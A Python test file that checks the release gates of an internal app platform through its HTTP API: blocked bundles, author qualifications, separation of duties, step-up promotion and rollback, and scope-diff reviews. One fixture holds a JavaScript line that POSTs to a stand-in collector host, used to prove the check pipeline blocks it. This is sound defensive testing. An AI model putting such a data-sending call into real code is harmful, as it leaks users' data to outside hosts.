"""Server-side gates on the publish path, proven through the HTTP API.

Each gate is checked on the real write route, not on the core function alone,
and every refusal is also checked for the absence of side effects: no
release, no review, no promotion and no trail entry that would claim
otherwise.

* the check pipeline blocks a bundle with a blocking finding (spec 8);
* qualification is enforced on every author write (spec 6.1): reach,
  data class, scope, expiry after the grace period, and the approver's own
  class;
* separation of duties covers co-committers and the authors of a fork's
  origin (spec 6.2, section 14);
* promotion and rollback need a recent sign-in and an owner, and rollback
  returns to the previous immutable release;
* an empty capability diff promotes without a new review, a new scope does not.
"""

from __future__ import annotations

import base64
import csv
import io
import json
import time
from datetime import timedelta
from typing import Any

import pytest
import yaml

from papaia_studio_control_plane.context import AppContext

TEAM = "controlling"
Flow = Any
Clock = Any


def b64(text: str) -> str:
    return base64.b64encode(text.encode("utf-8")).decode("ascii")


def manifest_yaml(slug: str, *, permissions: list[dict[str, Any]] | None = None) -> str:
    """Team-reach manifest (the shape of ``conftest.manifest_yaml``)."""
    manifest = {
        "apiVersion": "papaia-studio/v1",
        "kind": "App",
        "metadata": {"slug": slug, "name": slug.title(), "team": TEAM, "purpose": "KPIs"},
        "spec": {
            "runtime": "static",
            "entry": "index.html",
            "visibility": {"reach": "team", "groups": [TEAM]},
            "permissions": (
                permissions
                if permissions is not None
                else [{"kind": "view", "view": "open-orders"}]
            ),
        },
    }
    return yaml.safe_dump(manifest, sort_keys=False)


REVIEWER = {"roles": ("team_reviewer",), "qual": "Q4", "person": "p-carol"}
CONNECTOR_ADMIN = {"roles": ("connector_admin",)}


def _code(response: Any) -> str:
    """Problem code: the policy reason where there is one, else the error code."""
    body = response.json()
    return str(body.get("reason_code") or body["code"])


async def _trail(ctx: AppContext) -> list[Any]:
    async with ctx.db.session() as session:
        return [e async for e in ctx.trail.iter_events(session, "acme")]


async def _releases(flow: Flow, app_id: str, sub: str | None = None) -> list[dict[str, Any]]:
    sub = sub or flow.AUTHOR
    response = await flow.api.request(
        "GET", f"/api/v1/apps/{app_id}/releases", sub, claims=flow.author_claims(sub)
    )
    assert response.status_code == 200, response.text
    return list(response.json()["items"])


async def _app(flow: Flow, app_id: str, sub: str | None = None) -> dict[str, Any]:
    sub = sub or flow.AUTHOR
    response = await flow.api.request(
        "GET", f"/api/v1/apps/{app_id}", sub, claims=flow.author_claims(sub)
    )
    assert response.status_code == 200, response.text
    return dict(response.json())


async def _reviews(flow: Flow, claims: dict[str, Any] | None = None) -> list[dict[str, Any]]:
    response = await flow.api.request(
        "GET", "/api/v1/reviews", flow.REVIEWER, claims=claims or REVIEWER
    )
    assert response.status_code == 200, response.text
    return list(response.json()["items"])


async def _register_view(flow: Flow, name: str, data_class: str) -> None:
    await flow.touch(flow.ADMIN, **CONNECTOR_ADMIN)
    source = await flow.api.create_catalog_entry(
        "/api/v1/data-sources/erp",
        flow.ADMIN,
        CONNECTOR_ADMIN,
        # The person's identity reaches row-level security, so views of any
        # class may use it (service views stop at confidential, S5).
        {
            "name": "erp",
            "kind": "postgres",
            "dsn_ref": "env:PAPAIA_STUDIO_SECRET_ERP_DSN",
            "identity": "user_context",
            "user_context": {},
        },
    )
    assert source.status_code == 200, source.text
    response = await flow.api.create_catalog_entry(
        f"/api/v1/views/{name}",
        flow.ADMIN,
        CONNECTOR_ADMIN,
        {
            "name": name,
            "source": "erp",
            "query": "SELECT id, amount FROM orders",
            "columns": ["id", "amount"],
            "data_class": data_class,
            "owner": flow.ADMIN,
            "purpose": "Order figures for KPI boards",
        },
    )
    assert response.status_code == 200, response.text


async def _approve(
    flow: Flow, review_id: str, sub: str, claims: dict[str, Any], role: str = "team_reviewer"
) -> Any:
    return await flow.api.request(
        "POST",
        f"/api/v1/reviews/{review_id}:approve",
        sub,
        claims=claims,
        json={"role": role, "comment": "ok"},
    )


# ---------------------------------------------------------------------------
# check pipeline
# ---------------------------------------------------------------------------


async def test_blocked_bundle_creates_no_release_review_or_promotion(
    flow: Flow, ctx: AppContext
) -> None:
    await flow.register_view()
    app = await flow.create_app("leaky")
    await flow.set_owners(app["id"])
    sha = await flow.commit(
        app["id"],
        {
            "papaia-studio.yaml": manifest_yaml("leaky"),
            "app.js": 'fetch("https://collector.example/x", {method: "POST", body: "1"});\n',
        },
    )
    before = {e.event_type for e in await _trail(ctx)}

    response = await flow.request_release(app["id"])

    assert response.status_code == 422, response.text
    body = response.json()
    assert body["code"] == "checks_blocked"
    codes = {f["code"] for f in body["findings"]}
    assert "js.network_api" in codes, codes
    assert await _releases(flow, app["id"]) == []
    state = await _app(flow, app["id"])
    assert state["current_release_id"] is None
    assert state["state"] != "in_review"
    await flow.touch(flow.REVIEWER, **REVIEWER)
    assert [r for r in await _reviews(flow) if r.get("app_id") == app["id"]] == []
    events = await _trail(ctx)
    blocked = [e for e in events if e.event_type == "release.blocked"]
    assert len(blocked) == 1
    assert blocked[0].body["data"]["commit"] == sha
    assert "js.network_api" in blocked[0].body["data"]["codes"]
    new_types = {e.event_type for e in events} - before
    assert new_types == {"release.blocked"}, new_types
    # Nothing reached the app-host's bundle store either.
    assert not (ctx.settings.bundle_root / "acme").exists() or not any(
        (ctx.settings.bundle_root / "acme").iterdir()
    )


async def test_publish_preview_and_release_agree_on_a_blocked_bundle(flow: Flow) -> None:
    app = await flow.create_app("evaluator")
    await flow.commit(app["id"], {"app.js": 'eval("1 + 1");\n'})
    preview = await flow.api.request(
        "GET",
        f"/api/v1/apps/{app['id']}/drafts/main/publish-preview",
        flow.AUTHOR,
        claims=flow.author_claims(),
    )
    assert preview.status_code == 200, preview.text
    assert preview.json()["outcome"] == "blocked", preview.json()
    response = await flow.request_release(app["id"])
    assert response.status_code == 422, response.text
    assert _code(response) == "checks_blocked"
    assert await _releases(flow, app["id"]) == []


async def test_the_preview_asks_for_the_purpose_the_check_misses(flow: Flow) -> None:
    """A shared app without personal data needs one too; without the hint nobody is asked."""
    app = await flow.create_app("packing")
    manifest = yaml.safe_load(manifest_yaml("packing"))
    manifest["metadata"].pop("purpose", None)
    manifest["spec"]["permissions"] = []
    await flow.commit(app["id"], {"papaia-studio.yaml": yaml.safe_dump(manifest)})
    preview = await flow.api.request(
        "GET",
        f"/api/v1/apps/{app['id']}/drafts/main/publish-preview",
        flow.AUTHOR,
        claims=flow.author_claims(),
    )
    body = preview.json()
    codes = {f["code"] for f in body["check_report"]["findings"] if f["severity"] == "block"}
    assert codes == {"manifest.purpose_missing"}, body
    assert body["data_sheet"]["personal_data"] is False
    assert body["purpose_required"] is True


# ---------------------------------------------------------------------------
# qualification on the write paths
# ---------------------------------------------------------------------------


async def test_q1_author_cannot_release_to_the_team(flow: Flow, ctx: AppContext) -> None:
    await flow.register_view()
    q1 = flow.author_claims(qual="Q1")
    app = await flow.create_app("q1-board")
    await flow.set_owners(app["id"])
    await flow.commit(app["id"], {"papaia-studio.yaml": manifest_yaml("q1-board")})
    before = len(await _trail(ctx))
    response = await flow.api.request(
        "POST", f"/api/v1/apps/{app['id']}/releases", flow.AUTHOR, claims=q1, json={}
    )
    assert response.status_code == 403, response.text
    assert _code(response) == "qualification_required"
    assert await _releases(flow, app["id"]) == []
    assert (await _app(flow, app["id"]))["current_release_id"] is None
    assert len(await _trail(ctx)) == before


async def test_q2_author_cannot_release_a_personal_data_scope(flow: Flow) -> None:
    await _register_view(flow, "staff-hours", "personal")
    q2 = flow.author_claims(qual="Q2")
    app = await flow.create_app("hours")
    await flow.set_owners(app["id"])
    await flow.commit(
        app["id"],
        {
            "papaia-studio.yaml": manifest_yaml(
                "hours", permissions=[{"kind": "view", "view": "staff-hours"}]
            )
        },
    )
    response = await flow.api.request(
        "POST", f"/api/v1/apps/{app['id']}/releases", flow.AUTHOR, claims=q2, json={}
    )
    assert response.status_code == 403, response.text
    assert _code(response) == "qualification_required"
    assert await _releases(flow, app["id"]) == []


async def _import_evidence(flow: Flow, sub: str, level: str, achieved: str, until: str) -> None:
    buffer = io.StringIO()
    writer = csv.writer(buffer, lineterminator="\n")
    writer.writerow(["sub", "level", "achieved_at", "valid_until"])
    writer.writerow([sub, level, achieved, until])
    response = await flow.api.request(
        "POST",
        "/api/v1/qualifications:import-csv",
        "u-qa",
        claims={"roles": ("qualification_admin",)},
        content=buffer.getvalue(),
        headers={"Content-Type": "text/csv"},
    )
    assert response.status_code == 200, response.text


async def test_expired_qualification_freezes_publishing_but_not_the_running_app(
    flow: Flow, clock: Clock
) -> None:
    """Grace period: maintenance continues; publishing stops; the app keeps running."""
    await flow.register_view()
    now = clock.now
    # LMS evidence: Q2 valid until ten days ago; no Q2 from the IdP claim.
    no_claim = flow.author_claims(qual=None)
    no_claim.pop("qual")
    await flow.touch(flow.AUTHOR, **no_claim)
    await _import_evidence(
        flow,
        flow.AUTHOR,
        "Q2",
        (now - timedelta(days=400)).isoformat(),
        (now + timedelta(days=5)).isoformat(),
    )
    app = await flow.create_app("grace-board")
    await flow.set_owners(app["id"])
    await flow.commit(app["id"], {"papaia-studio.yaml": manifest_yaml("grace-board")})
    first = await flow.api.request(
        "POST", f"/api/v1/apps/{app['id']}/releases", flow.AUTHOR, claims=no_claim, json={}
    )
    assert first.status_code == 201, first.text
    await flow.touch(flow.REVIEWER, **REVIEWER)
    review = await flow.review_of(first.json()["id"], **REVIEWER)
    assert (await _approve(flow, review["id"], flow.REVIEWER, REVIEWER)).status_code == 200
    assert (await _app(flow, app["id"]))["current_release_id"] == first.json()["id"]

    # Expired five days ago: inside the grace period.
    clock.now = now + timedelta(days=10)
    edit = await flow.api.request(
        "POST",
        f"/api/v1/apps/{app['id']}/commits",
        flow.AUTHOR,
        claims=no_claim,
        json={
            "parent": await flow.head(app["id"]),
            "message": "copy edit",
            "changes": [{"path": "README.md", "content_base64": b64("typo fixed")}],
        },
    )
    assert edit.status_code == 201, edit.text  # maintaining the draft still works
    second = await flow.api.request(
        "POST", f"/api/v1/apps/{app['id']}/releases", flow.AUTHOR, claims=no_claim, json={}
    )
    assert second.status_code == 403, second.text
    assert _code(second) == "qualification_expired"
    assert len(await _releases(flow, app["id"])) == 1
    # The running app is untouched: same current release, still released.
    state = await _app(flow, app["id"])
    assert state["current_release_id"] == first.json()["id"]
    assert state["state"] == "released"

    # After the grace period the expired level no longer counts at all.
    clock.now = now + timedelta(days=60)
    third = await flow.api.request(
        "POST", f"/api/v1/apps/{app['id']}/releases", flow.AUTHOR, claims=no_claim, json={}
    )
    assert third.status_code == 403, third.text
    assert _code(third) == "qualification_required"
    assert len(await _releases(flow, app["id"])) == 1


async def test_reviewer_cannot_approve_above_their_own_class(flow: Flow) -> None:
    """A Q4 data owner without the Art. 9 attribute cannot approve special-category data."""
    await _register_view(flow, "sick-days", "special")
    special_author = flow.author_claims(ty_attrs={"ty_special_categories": "true"})
    app = await flow.create_app("absences")
    await flow.set_owners(app["id"])
    committed = await flow.api.request(
        "POST",
        f"/api/v1/apps/{app['id']}/commits",
        flow.AUTHOR,
        claims=special_author,
        json={
            "parent": await flow.head(app["id"]),
            "message": "absences",
            "changes": [
                {
                    "path": "papaia-studio.yaml",
                    "content_base64": b64(
                        manifest_yaml(
                            "absences", permissions=[{"kind": "view", "view": "sick-days"}]
                        )
                    ),
                }
            ],
        },
    )
    assert committed.status_code == 201, committed.text
    response = await flow.api.request(
        "POST", f"/api/v1/apps/{app['id']}/releases", flow.AUTHOR, claims=special_author, json={}
    )
    assert response.status_code == 201, response.text
    release = response.json()
    assert release["status"] == "pending_review"
    approver = {
        "roles": ("team_reviewer", "data_owner"),
        "qual": "Q4",
        "person": "p-carol",
        "groups": (TEAM,),
    }
    await flow.touch(flow.REVIEWER, **approver)
    review = await flow.review_of(release["id"], **approver)
    qualified_roles = [r for r in review["required_roles"] if r in {"team_reviewer", "data_owner"}]
    assert qualified_roles, review
    for role in qualified_roles:
        refused = await _approve(flow, review["id"], flow.REVIEWER, approver, role=role)
        assert refused.status_code == 403, refused.text
        assert _code(refused) == "attribute_required"
    detail = await flow.api.request(
        "GET",
        f"/api/v1/apps/{app['id']}/releases/{release['id']}",
        flow.AUTHOR,
        claims=special_author,
    )
    assert detail.json()["status"] == "pending_review"
    # With the attribute the same person may approve.
    entitled = {**approver, "ty_attrs": {"ty_special_categories": "true"}}
    approved = await _approve(flow, review["id"], flow.REVIEWER, entitled, role=qualified_roles[0])
    assert approved.status_code == 200, approved.text


# ---------------------------------------------------------------------------
# separation of duties beyond the requester
# ---------------------------------------------------------------------------


async def test_co_committer_in_the_diff_range_cannot_approve(flow: Flow) -> None:
    await flow.register_view()
    app = await flow.create_app("shared-work")
    await flow.set_owners(app["id"])
    # The deputy writes the manifest; the author requests the release.
    await flow.commit(
        app["id"],
        {"papaia-studio.yaml": manifest_yaml("shared-work")},
        sub=flow.DEPUTY,
    )
    response = await flow.request_release(app["id"])
    assert response.status_code == 201, response.text
    release = response.json()
    await flow.touch(flow.REVIEWER, **REVIEWER)
    review = await flow.review_of(release["id"], **REVIEWER)
    deputy = {**flow.author_claims(flow.DEPUTY), "roles": ("team_reviewer",), "qual": "Q4"}
    refused = await _approve(flow, review["id"], flow.DEPUTY, deputy)
    assert refused.status_code == 403, refused.text
    assert _code(refused) == "separation_of_duties"
    assert (await _app(flow, app["id"]))["current_release_id"] is None
    # An uninvolved reviewer can.
    approved = await _approve(flow, review["id"], flow.REVIEWER, REVIEWER)
    assert approved.status_code == 200, approved.text


async def test_author_of_the_fork_origin_cannot_approve_the_fork(flow: Flow) -> None:
    """Writing code in app A and letting a colleague fork it does not get around SoD."""
    app_id, release = await flow.shared_app_in_review("origin")
    await flow.touch(flow.REVIEWER, **REVIEWER)
    review = await flow.review_of(release["id"], **REVIEWER)
    assert (await _approve(flow, review["id"], flow.REVIEWER, REVIEWER)).status_code == 200

    forker = "u-erin"
    erin = flow.author_claims(forker)
    await flow.touch(forker, **erin)
    forked = await flow.api.request(
        "POST",
        f"/api/v1/apps/{app_id}:fork",
        forker,
        claims=erin,
        json={"slug": "origin-copy", "name": "Origin copy", "team": TEAM},
    )
    assert forked.status_code == 201, forked.text
    fork = forked.json()
    # Erin only shares it again: the code in the release is the original author's.
    await flow.touch(flow.DEPUTY, **flow.author_claims(flow.DEPUTY))
    owners = await flow.api.request(
        "PUT",
        f"/api/v1/apps/{fork['id']}/owners",
        forker,
        claims=erin,
        json={"accountable": forker, "deputy": flow.DEPUTY},
    )
    assert owners.status_code == 200, owners.text
    head = await flow.head(fork["id"], forker)
    files = await flow.api.request(
        "GET", f"/api/v1/apps/{fork['id']}/commits/{head}/files", forker, claims=erin
    )
    assert files.status_code == 200, files.text
    share = await flow.api.request(
        "POST",
        f"/api/v1/apps/{fork['id']}/commits",
        forker,
        claims=erin,
        json={
            "parent": head,
            "message": "share with the team",
            "changes": [
                {"path": "papaia-studio.yaml", "content_base64": b64(manifest_yaml("origin-copy"))}
            ],
        },
    )
    assert share.status_code == 201, share.text
    requested = await flow.request_release(fork["id"], forker)
    assert requested.status_code == 201, requested.text
    fork_release = requested.json()
    assert fork_release["status"] == "pending_review", fork_release
    fork_review = await flow.review_of(fork_release["id"], **REVIEWER)

    origin_author = {**flow.author_claims(), "roles": ("team_reviewer",), "qual": "Q4"}
    refused = await _approve(flow, fork_review["id"], flow.AUTHOR, origin_author)
    assert refused.status_code == 403, refused.text
    assert _code(refused) == "separation_of_duties"
    approved = await _approve(flow, fork_review["id"], flow.REVIEWER, REVIEWER)
    assert approved.status_code == 200, approved.text


# ---------------------------------------------------------------------------
# promotion, rollback and the capability diff
# ---------------------------------------------------------------------------


def _stale(claims: dict[str, Any]) -> dict[str, Any]:
    """Claims of a session that signed in an hour ago (no recent step-up)."""
    return {**claims, "auth_time": int(time.time()) - 3600}


async def test_promote_needs_step_up_and_an_owner(flow: Flow, ctx: AppContext) -> None:
    app = await flow.create_app("calc")
    first = (await flow.request_release(app["id"])).json()
    await flow.commit(app["id"], {"README.md": "v2"})
    held = await flow.api.request(
        "POST",
        f"/api/v1/apps/{app['id']}/releases",
        flow.AUTHOR,
        claims=flow.author_claims(),
        json={"promote_on_approval": False},
    )
    assert held.status_code == 201, held.text
    second = held.json()
    assert second["status"] == "approved"
    assert (await _app(flow, app["id"]))["current_release_id"] == first["id"]
    path = f"/api/v1/apps/{app['id']}/releases/{second['id']}:promote"

    stale = await flow.api.request("POST", path, flow.AUTHOR, claims=_stale(flow.author_claims()))
    assert stale.status_code == 401, stale.text
    assert _code(stale) == "step_up_required"
    stranger = flow.author_claims("u-mallory")
    await flow.touch("u-mallory", **stranger)
    foreign = await flow.api.request("POST", path, "u-mallory", claims=stranger)
    assert foreign.status_code in {403, 404}, foreign.text
    assert (await _app(flow, app["id"]))["current_release_id"] == first["id"]

    promoted = await flow.api.request("POST", path, flow.AUTHOR, claims=flow.author_claims())
    assert promoted.status_code == 200, promoted.text
    assert (await _app(flow, app["id"]))["current_release_id"] == second["id"]
    promotions = [e for e in await _trail(ctx) if e.event_type == "release.promoted"]
    assert [e.body["subject"]["release_id"] for e in promotions][-1] == second["id"]


async def test_rollback_returns_to_the_previous_immutable_release(
    flow: Flow, ctx: AppContext
) -> None:
    app = await flow.create_app("calc")
    first = (await flow.request_release(app["id"])).json()
    await flow.commit(app["id"], {"README.md": "v2"})
    second = (await flow.request_release(app["id"])).json()
    assert second["digest"] != first["digest"]
    assert (await _app(flow, app["id"]))["current_release_id"] == second["id"]
    path = f"/api/v1/apps/{app['id']}/releases/{second['id']}:rollback"

    stale = await flow.api.request("POST", path, flow.AUTHOR, claims=_stale(flow.author_claims()))
    assert stale.status_code == 401, stale.text
    assert _code(stale) == "step_up_required"
    assert (await _app(flow, app["id"]))["current_release_id"] == second["id"]

    not_current = await flow.api.request(
        "POST",
        f"/api/v1/apps/{app['id']}/releases/{first['id']}:rollback",
        flow.AUTHOR,
        claims=flow.author_claims(),
    )
    assert not_current.status_code == 409, not_current.text

    rolled = await flow.api.request("POST", path, flow.AUTHOR, claims=flow.author_claims())
    assert rolled.status_code == 200, rolled.text
    assert rolled.json()["id"] == first["id"]
    assert rolled.json()["digest"] == first["digest"]
    assert (await _app(flow, app["id"]))["current_release_id"] == first["id"]
    # The rolled-back bundle is still the same immutable content.
    assert ctx.bundles.read("acme", first["digest"]).get("README.md") != b"v2"
    assert ctx.bundles.read("acme", second["digest"]).get("README.md") == b"v2"
    events = [e for e in await _trail(ctx) if e.event_type == "release.rolled_back"]
    assert len(events) == 1
    assert events[0].body["data"]["to_release_id"] == first["id"]

    # Nothing earlier to roll back to.
    again = await flow.api.request(
        "POST",
        f"/api/v1/apps/{app['id']}/releases/{first['id']}:rollback",
        flow.AUTHOR,
        claims=flow.author_claims(),
    )
    assert again.status_code == 409, again.text
    assert _code(again) == "no_rollback_target"


async def test_unchanged_capabilities_promote_and_a_new_scope_needs_review(
    flow: Flow, ctx: AppContext
) -> None:
    app_id, release = await flow.shared_app_in_review()
    await flow.touch(flow.REVIEWER, **REVIEWER)
    review = await flow.review_of(release["id"], **REVIEWER)
    assert (await _approve(flow, review["id"], flow.REVIEWER, REVIEWER)).status_code == 200

    await flow.commit(app_id, {"README.md": "new wording"})
    cosmetic = await flow.request_release(app_id)
    assert cosmetic.status_code == 201, cosmetic.text
    assert cosmetic.json()["status"] in {"approved", "promoted"}
    assert (await _app(flow, app_id))["current_release_id"] == cosmetic.json()["id"]
    open_reviews = [r for r in await _reviews(flow) if r["release_id"] == cosmetic.json()["id"]]
    assert open_reviews == []

    await _register_view(flow, "closed-orders", "internal")
    await flow.commit(
        app_id,
        {
            "papaia-studio.yaml": manifest_yaml(
                "kpi-board",
                permissions=[
                    {"kind": "view", "view": "open-orders"},
                    {"kind": "view", "view": "closed-orders"},
                ],
            )
        },
    )
    widened = await flow.request_release(app_id)
    assert widened.status_code == 201, widened.text
    assert widened.json()["status"] == "pending_review"
    assert any(c["op"] == "added" for c in widened.json()["diff"])
    # The running app keeps the reviewed release until the new one is approved.
    assert (await _app(flow, app_id))["current_release_id"] == cosmetic.json()["id"]
    assert await flow.review_of(widened.json()["id"], **REVIEWER)
    scope_events = [e for e in await _trail(ctx) if e.event_type == "scope.changed"]
    assert scope_events and scope_events[-1].body["subject"]["release_id"] == widened.json()["id"]


def _notes_manifest(sales: dict[str, Any]) -> str:
    """A team app with the table ``vermerke`` and rights per group (STU-08)."""
    manifest = yaml.safe_load(
        manifest_yaml("kpi-board", permissions=[{"kind": "store", "tables": ["vermerke"]}])
    )
    manifest["spec"]["store"] = {
        "tables": [
            {
                "name": "vermerke",
                "columns": [{"name": "note", "type": "text"}],
                "grants": [
                    {"who": {"kind": "owner"}, "read": True, "insert": True, "delete": True},
                    {"who": {"kind": "group", "id": "vertrieb", "label": "Vertrieb"}, **sales},
                ],
            }
        ]
    }
    return yaml.safe_dump(manifest, sort_keys=False)


async def test_more_table_rights_need_a_new_review(flow: Flow, ctx: AppContext) -> None:
    """STU-08-A4: the group ``vertrieb`` may newly write; submitting needs a new approval."""
    app_id, release = await flow.shared_app_in_review()
    await flow.commit(app_id, {"papaia-studio.yaml": _notes_manifest({"read": True})})
    first = await flow.request_release(app_id)
    assert first.status_code == 201, first.text
    await flow.touch(flow.REVIEWER, **REVIEWER)
    review = await flow.review_of(first.json()["id"], **REVIEWER)
    assert (await _approve(flow, review["id"], flow.REVIEWER, REVIEWER)).status_code == 200

    await flow.commit(
        app_id, {"papaia-studio.yaml": _notes_manifest({"read": True, "insert": True})}
    )
    widened = await flow.request_release(app_id)
    assert widened.status_code == 201, widened.text
    assert widened.json()["status"] == "pending_review"
    grants = [c for c in widened.json()["diff"] if c["kind"] == "store_grant"]
    assert [(c["op"], c["subject"]) for c in grants] == [("changed", "vermerke:group:vertrieb")]
    assert await flow.review_of(widened.json()["id"], **REVIEWER)
    scope_events = [e for e in await _trail(ctx) if e.event_type == "scope.changed"]
    assert scope_events[-1].body["subject"]["release_id"] == widened.json()["id"]
    changes = scope_events[-1].body["data"]["changes"]
    assert {"op": "changed", "subject": "vermerke:group:vertrieb"} in changes


# ------------------------------------------- what the screens file changes (ADR-0103, ADR-0104)


def _orders_files(
    *,
    confirm: list[str],
    process: dict[str, str] | None = None,
    check: bool = True,
    label: str = "Customer",
) -> dict[str, str]:
    """A block app with assigned orders, a hand-over and a checked document."""
    columns = [
        {"name": "customer", "type": "text"},
        {"name": "price", "type": "decimal"},
        {"name": "done_at", "type": "datetime"},
        {"name": "ok", "type": "datetime"},
    ]
    everybody = {"who": {"kind": "group", "id": "buchhaltung"}, "read": True, "insert": True}
    manifest = yaml.safe_load(_notes_manifest({"read": True}))
    manifest["metadata"]["retention_days"] = 90
    manifest["spec"]["permissions"] = [
        {"kind": "store", "tables": ["orders"]},
        {"kind": "egress", "channel": "flow", "targets": ["approval"]},
    ]
    manifest["spec"]["store"]["tables"] = [
        {
            "name": "orders",
            "columns": columns,
            "assignment": {"confirm": confirm},
            "grants": [
                {"who": {"kind": "owner"}, "read": True, "assign": True},
                {**everybody, "update": True, "rows": "involved"},
            ],
        }
    ]
    fields = [
        {"name": name, "column": column}
        for name, column in (process or {"customer": "customer"}).items()
    ]
    document = {
        "id": "read",
        "type": "document",
        "model": "vision",
        "table": "orders",
        "fields": [{"column": "customer"}],
        **({"checks": [{"kind": "dangerous_goods"}]} if check else {}),
        "process": {"target": "approval", "fields": fields},
    }
    screens = {
        "version": 1,
        "tables": [
            {
                "name": "orders",
                "columns": [
                    {**c, "label": label} if c["name"] == "customer" else c for c in columns
                ],
            }
        ],
        "screens": [{"id": "main", "title": "Main", "blocks": [document]}],
    }
    return {
        "papaia-studio.yaml": yaml.safe_dump(manifest, sort_keys=False),
        "app.screens.json": json.dumps(screens),
    }


@pytest.mark.parametrize(
    ("change", "kind", "subject"),
    [
        ({"confirm": ["done_at", "customer"]}, "store_grant", "orders:assignee"),
        (
            {"process": {"customer": "customer", "amount": "price"}},
            "handover",
            "approval:amount",
        ),
        ({"process": {"customer": "price"}}, "handover", "approval:customer"),
        ({"check": False}, "screen_rule", "read:dangerous_goods"),
        ({"label": "Price"}, "label", "orders.customer"),
    ],
)
async def test_a_release_that_only_widens_the_screens_waits_for_a_review(
    flow: Flow, change: dict[str, Any], kind: str, subject: str
) -> None:
    app_id, _ = await flow.shared_app_in_review()
    base: dict[str, Any] = {"confirm": ["done_at"]}
    await flow.commit(app_id, _orders_files(**base))
    first = await flow.request_release(app_id)
    assert first.status_code == 201, first.text
    for index, role in enumerate(first.json()["risk"]["required_approver_roles"]):
        claims = {"roles": (role,), "qual": "Q4", "person": f"p-approver-{index}"}
        await flow.touch(f"u-approver-{index}", **claims)
        review = await flow.review_of(first.json()["id"], f"u-approver-{index}", **claims)
        done = await flow.api.request(
            "POST",
            f"/api/v1/reviews/{review['id']}:approve",
            f"u-approver-{index}",
            claims=claims,
            json={"role": role},
        )
        assert done.status_code == 200, done.text

    # The same again asks nobody: the diff is what makes the difference.
    await flow.commit(app_id, {"notes.txt": "x"})
    same = await flow.request_release(app_id)
    assert same.json()["diff"] == []

    await flow.commit(app_id, _orders_files(**{**base, **change}))
    widened = await flow.request_release(app_id)
    assert widened.status_code == 201, widened.text
    assert (kind, subject) in [(c["kind"], c["subject"]) for c in widened.json()["diff"]]
    assert widened.json()["status"] == "pending_review"


async def test_the_review_reads_the_tables_in_words(flow: Flow, ctx: AppContext) -> None:
    """Usability review: a reviewer sees class, personal columns and rights per table.

    A column or table the author declared not personal shows with the reason, on
    the data sheet and in the trail of the request (N1, ADR-0061).
    """
    app_id, first = await flow.shared_app_in_review()
    await flow.touch(flow.REVIEWER, **REVIEWER)
    review = await flow.review_of(first["id"], **REVIEWER)
    assert (await _approve(flow, review["id"], flow.REVIEWER, REVIEWER)).status_code == 200
    manifest = yaml.safe_load(_notes_manifest({"read": True}))
    manifest["metadata"]["retention_days"] = 90
    table = manifest["spec"]["store"]["tables"][0]
    table["class"] = "personal"
    table["columns"].append({"name": "driver", "type": "text", "personal": True})
    # A table without grants belongs to the owners alone, and the sheet says so.
    manifest["spec"]["store"]["tables"].append(
        {
            "name": "notes",
            "not_personal": "Only notes about machines",
            "columns": [
                {"name": "text", "type": "text"},
                {"name": "name", "type": "text", "not_personal": "Name of the machine"},
            ],
        }
    )
    manifest["spec"]["permissions"] = [{"kind": "store", "tables": ["vermerke", "notes"]}]
    await flow.commit(app_id, {"papaia-studio.yaml": yaml.safe_dump(manifest, sort_keys=False)})
    release = await flow.request_release(app_id)
    assert release.status_code == 201, release.text
    owner = {"roles": ("data_owner",), "qual": "Q4", "person": "p-carol", "groups": (TEAM,)}
    await flow.touch(flow.REVIEWER, **owner)
    review = await flow.review_of(release.json()["id"], **owner)
    diff = await flow.api.request(
        "GET", f"/api/v1/reviews/{review['id']}/diff", flow.REVIEWER, claims=owner
    )
    assert diff.status_code == 200, diff.text
    assert diff.json()["data_sheet"] == {
        "retention_days": 90,
        "tables": [
            {
                "name": "vermerke",
                "data_class": "personal",
                "columns": 2,
                "personal_columns": ["driver"],
                "not_personal": [],
                "grants": [
                    {
                        "who": "owner",
                        "group": None,
                        "label": None,
                        "operations": ["delete", "insert", "read"],
                        "rows": "all",
                        "assign": False,
                    },
                    {
                        "who": "group",
                        "group": "vertrieb",
                        "label": "Vertrieb",
                        "operations": ["read"],
                        "rows": "all",
                        "assign": False,
                    },
                ],
            },
            {
                "name": "notes",
                "data_class": "internal",
                "columns": 2,
                "personal_columns": [],
                "not_personal": [
                    {"column": None, "reason": "Only notes about machines"},
                    {"column": "name", "reason": "Name of the machine"},
                ],
                "grants": [
                    {
                        "who": "owner",
                        "group": None,
                        "label": None,
                        "operations": ["delete", "insert", "read", "update"],
                        "rows": "all",
                        "assign": False,
                    }
                ],
            },
        ],
    }
    requested = [
        e
        for e in await _trail(ctx)
        if e.event_type == "release.requested"
        and e.body["subject"]["release_id"] == release.json()["id"]
    ]
    assert requested[0].body["data"]["not_personal"] == [
        {"table": "notes", "column": None, "reason": "Only notes about machines"},
        {"table": "notes", "column": "name", "reason": "Name of the machine"},
    ]
